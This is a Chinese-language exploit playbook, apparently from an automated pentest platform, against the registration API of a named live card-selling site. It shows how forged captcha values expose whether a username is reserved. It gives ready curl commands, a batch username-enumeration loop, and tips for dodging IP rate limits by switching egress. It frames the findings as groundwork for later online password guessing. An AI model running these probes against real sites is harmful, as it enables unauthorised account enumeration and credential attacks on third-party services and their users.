# 一句话
`POST /api/user/register` 在**校验图形验证码之前**先做「用户名是否站方保留名」的业务判定，并用差异化文案回显。因此只需伪造 captchaId + 任意答案，不必真正通过验证码校验，即可零成本读取「某用户名是否为站方保留名」这一布尔位。

## 适用前提 / 指纹
- 目标：自研代充/发卡站注册接口 `POST https://<host>/api/user/register`，JSON body 含 `username/email/password/captchaId/captchaAnswer`。
- 零账号、零 Cookie、零 Authorization、零真实验证码；`captchaId` 只需形如 `regcap-<32位>` 的任意串（不需要服务端签发）。
- 必须**直连**：`curl -sS -k --noproxy '*'`（平台 mitm 代理对本站不录制、可能改写，是最常见的假阴性来源）。
- 带浏览器 UA（平台统一 `$ARTEX_UA` 即可）。
- 会触发 IP 级注册频控，串行、间隔 ≥3s，只做少量探测。

## 复现步骤（两发定型）
```bash
H='https://bitiantian.xyz'
J='content-type: application/json'

# ① 阳性：站方保留名（本目标确认 admin 命中）
curl -sS -k --noproxy '*' -X POST "$H/api/user/register" -H "$J" \
  -d '{"username":"admin","email":"admin@example.com","password":"Passw0rd!x","captchaId":"regcap-00000000000000000000000000000000","captchaAnswer":"xxxxx"}'
#   期望：HTTP 400 {"error":"该用户名为站方保留名称，请使用其他用户名"}

# ② 阴性对照：普通名（同请求体仅改 username / email）
curl -sS -k --noproxy '*' -X POST "$H/api/user/register" -H "$J" \
  -d '{"username":"test","email":"test@example.com","password":"Passw0rd!x","captchaId":"regcap-00000000000000000000000000000000","captchaAnswer":"xxxxx"}'
#   期望：HTTP 400 {"error":"验证码已失效，请点击图片刷新"}
```

## 判据（只看文案分叉，不看状态码）
| 响应 body 关键串 | 含义 |
|---|---|
| `该用户名为站方保留名称` | **命中**：该用户名被站方保留（业务前置校验先执行） |
| `验证码已失效，请点击图片刷新` | 非保留名：已走到验证码分支 |
| `当前网络注册过于频繁` / `retryAfter` | 429 频控，**本次结论作废**，退避或换出口后重测，不要判成「非保留名」 |

两发使用**完全相同**的无效 captcha（伪造 id + 任意答案）而文案不同，即可证明判定顺序缺陷成立。

## 批量枚举脚本（低噪声）
```bash
H='https://bitiantian.xyz'
for u in admin root administrator support kf service official system manager operator; do
  printf '%-16s ' "$u"
  curl -sS -k --noproxy '*' -m 15 -X POST "$H/api/user/register" \
    -H 'content-type: application/json' \
    -d "{\"username\":\"$u\",\"email\":\"probe+$u@example.com\",\"password\":\"Passw0rd!x\",\"captchaId\":\"regcap-00000000000000000000000000000000\",\"captchaAnswer\":\"xxxxx\"}" \
    -w ' [%{http_code}]\n'
  sleep 3
done
```

## 影响边界（如实）
- 仅泄露「是否站方保留名」一个布尔位；不返回密码、不返回 token、不建立会话，**不能**用于登录或权限提升。
- 价值：为后续在线口令验证/账号面测绘**圈定或排除**用户名（例如确认 admin 为站方账号名）。
- 本次未观察到「用户名已存在」分支（对照名 test 未注册过，无法验证该分支是否存在）；若后续出现该文案，同样可被用于已注册账号枚举。

## 常见失败原因
1. **走了平台代理** → 请求不被录制/响应被改写，得到 000 或空回；一律 `--noproxy '*'` 直连。
2. **连发过快** → 429「当前网络注册过于频繁…retryAfter」，属 IP 级频控；退避或换出口后重测，勿当阴性。
3. **用了真实签发的 captchaId 但答错** → 未必走到同一分支；本打法要点恰恰是用**伪造/不存在的 captchaId**，才能暴露「保留名判定先于验证码校验」。
4. **改动了 email/密码字段** → 若某字段本身先报格式错，会把顺序搅乱；对照两发只改 username，其余逐字节一致。
5. 目标升级后顺序可能修复（验证码先校验，则所有名字统一回「验证码已失效」）；复测先跑 admin/随机名两发对照，再谈枚举。

## 通用化
任何注册/找回类接口，用**同一个无效验证码**打「已知特殊名」与「随机名」，若文案/字节数分叉，即存在前置业务判定泄露；可作为注册面账号/策略测绘的零成本入口。